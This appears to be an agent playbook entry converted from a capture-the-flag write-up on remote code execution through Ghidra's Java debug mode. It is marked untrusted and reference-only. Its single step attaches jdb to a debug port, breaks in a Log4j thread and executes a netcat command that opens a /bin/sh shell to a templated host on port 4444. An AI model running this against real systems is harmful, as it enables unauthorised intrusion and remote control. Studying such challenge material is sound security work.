---
id: challenge-ghidra-debug-mode-rce-d4a0fb
name: ghidra debug mode rce
description: Public write-up for ghidra debug mode rce.
category: pwn
triggers: [ghidra debug mode rce, general, unknown, ghidra, debug, mode, rce]
tools: [netcat]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-000496e23b28
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# ghidra debug mode rce

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-000496e23b28.json` (`TECH-F07272CF935EF5F5`)
**Source validation:** `imported`

## When to use

- ghidra debug mode rce
- general
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
jdb -attach 127.0.0.1:18001
classpath
classes
Log4j2-TF-4-Scheduled-1[1] stop in org.apache.logging.log4j.core.util.WatchManager$WatchRunnable.run()
Log4j2-TF-4-Scheduled-1[1] print new java.lang.Runtime().exec("nc {target_ip} 4444 -e /bin/sh")
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
